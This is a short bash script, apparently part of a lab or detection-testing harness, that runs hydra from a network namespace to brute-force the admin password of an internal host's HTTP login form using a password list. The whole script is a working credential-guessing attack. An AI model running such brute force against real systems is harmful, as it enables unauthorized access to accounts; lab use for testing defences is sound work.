#!/usr/bin/env bash
# Fuerza bruta contra el formulario HTTP del nodo interno.
set -euo pipefail
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

cd /tmp
timeout 90 ip netns exec ext hydra -l admin -P "$CONFIG/passwords.txt" -t 4 -w 3 \
  "$VICTIMA" http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=Invalid credentials" >/dev/null 2>&1 || true
rm -f /tmp/hydra.restore
